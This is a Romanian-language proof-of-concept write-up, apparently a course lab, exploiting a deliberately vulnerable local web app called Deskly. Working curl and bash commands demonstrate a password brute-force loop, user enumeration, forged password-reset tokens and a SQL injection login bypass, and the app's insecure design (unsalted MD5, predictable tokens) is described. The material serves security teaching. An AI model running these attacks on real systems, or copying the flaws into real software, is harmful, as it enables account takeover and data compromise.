# Deskly v1 – Pașii de exploatare (PoC)

Toți pașii presupun că aplicația rulează pe `http://localhost:5000` în VM și că
ai deschis un terminal cu `username@hostname` vizibile (cerință de barem).

Pentru fiecare atac:
- copiezi comanda din terminal,
- captezi request/response complet (curl `-v` afișează headerele),
- (opțional) refaci atacul în Burp Suite pentru capturi suplimentare.

---

## 4.1 Password Policy slab

**Vulnerabilitate.** `register()` nu validează lungimea sau complexitatea parolei.

**PoC – creezi cont cu parolă de 1 caracter.**
```bash
curl -v -X POST http://localhost:5000/register \
     --data-urlencode "email=weak@deskly.local" \
     --data-urlencode "password=a"
```
Răspuns: `302` redirect către `/login` ⇒ contul a fost creat cu parola `a`.

**Impact.** Conturile sunt trivial de spart prin brute force / credential stuffing.

---

## 4.2 Stocare nesigură a parolelor (MD5, fără salt)

**PoC – inspectezi DB-ul direct.**
```bash
sqlite3 deskly.db "SELECT email, password_hash FROM users;"
```
Vei vedea hash-uri MD5 de 32 caractere hex. Apoi:
```bash
# crackare în 0.1 secunde cu un dict mic
echo -n "123456" | md5sum
# => e10adc3949ba59abbe56e057f20f883e
# = exact hash-ul lui alice
```
Sau, online, hash-urile MD5 ale parolelor comune sunt deja indexate
(crackstation.net etc.).

**Impact.** Dacă DB-ul este compromis, toate parolele sunt deduse imediat.

---

## 4.3 Brute force / lipsă rate limiting

**PoC – script Bash care încearcă o listă de parole comune.**
```bash
for pw in 123456 password qwerty admin letmein 12345 111111 abc123; do
    code=$(curl -s -o /dev/null -w "%{http_code}" -X POST http://localhost:5000/login \
        --data-urlencode "email=alice@deskly.local" \
        --data-urlencode "password=$pw")
    echo "tried $pw -> HTTP $code"
done
```
HTTP `200` = login eșuat (rămâne pe pagina de login), HTTP `302` = succes.
Nu există nicio blocare după N încercări.

**Impact.** Un script Hydra/Burp Intruder sparge conturile slabe în câteva minute.

---

## 4.4 User Enumeration

**PoC – mesaje diferite pentru user existent vs inexistent.**
```bash
# user inexistent
curl -s -X POST http://localhost:5000/login \
     --data-urlencode "email=nimeni@nicaieri.com" --data-urlencode "password=x" \
     | grep -o "Acest email nu este înregistrat\|Parolă incorectă"

# user existent, parolă greșită
curl -s -X POST http://localhost:5000/login \
     --data-urlencode "email=alice@deskly.local" --data-urlencode "password=x" \
     | grep -o "Acest email nu este înregistrat\|Parolă incorectă"
```
Primul răspuns = `Acest email nu este înregistrat`.
Al doilea = `Parolă incorectă`.

**Impact.** Atacatorul poate enumera conturile valide pentru phishing / brute force țintit.

---

## 4.5 Gestionare nesigură a sesiunilor

**PoC – inspectezi cookie-ul de sesiune.**
```bash
curl -v -X POST http://localhost:5000/login \
     --data-urlencode "email=alice@deskly.local" \
     --data-urlencode "password=123456" 2>&1 | grep -i "set-cookie"
```
Set-Cookie va arăta:
```
Set-Cookie: session=eyJ...; Expires=...; Path=/
```
**Lipsesc:** `HttpOnly`, `Secure`, `SameSite`.

În browser (DevTools → Console):
```js
document.cookie
// "session=eyJ..."   <-- accesibil din JS = furt prin XSS
```

**Impact.** Cookie-ul poate fi furat prin XSS, expediat pe HTTP necriptat și
folosit în atacuri CSRF cross-site.

---

## 4.6 Reset parolă nesigur (token predictibil + reutilizabil)

**Algoritmul:** `token = md5(user_id + "-" + timestamp_unix)`.

**PoC – ghicești token-ul fără să-l vezi.**
```bash
# Pas 1. Trigger forgot pentru alice (user_id=1).
curl -s -X POST http://localhost:5000/forgot \
     --data-urlencode "email=alice@deskly.local" >/dev/null

# Pas 2. Construiești token-uri pentru fiecare timestamp probabil
#         (în jurul orei când ai trimis cererea).
now=$(date +%s)
for delta in -2 -1 0 1 2; do
    t=$((now + delta))
    tok=$(echo -n "1-$t" | md5sum | awk '{print $1}')
    code=$(curl -s -o /dev/null -w "%{http_code}" \
           "http://localhost:5000/reset?token=$tok")
    echo "ts=$t -> $tok -> HTTP $code"
done
```
Token-ul corect returnează `200` (formularul de parolă nouă) în loc de `400`.

**Reutilizare.** După ce schimbi parola, repetă request-ul `POST /reset` cu același
token: schimbarea reușește din nou — token-ul nu este invalidat.

**Impact.** Atacatorul preia complet controlul contului fără acces la inbox.

---

## ★ Bonus: SQL Injection pe login

**PoC – bypass autentificare fără parolă validă.**
```bash
curl -v -c cookies.txt -X POST http://localhost:5000/login \
     --data-urlencode "email=' OR '1'='1' --" \
     --data-urlencode "password=anything"
```
Query-ul devine:
```sql
SELECT id, email, role FROM users
WHERE email = '' OR '1'='1' --' AND password_hash = '...'
```
`--` comentează restul, predicatul este mereu adevărat, primul user (alice = MANAGER)
este returnat ⇒ login reușit ca MANAGER fără să cunoști parola.

Cookie-ul de sesiune este salvat în `cookies.txt`. Verifică:
```bash
curl -b cookies.txt http://localhost:5000/dashboard | grep -A1 "Bun venit"
# Bun venit, alice@deskly.local
```

**Impact.** Compromitere completă a sistemului prin un singur câmp de input.
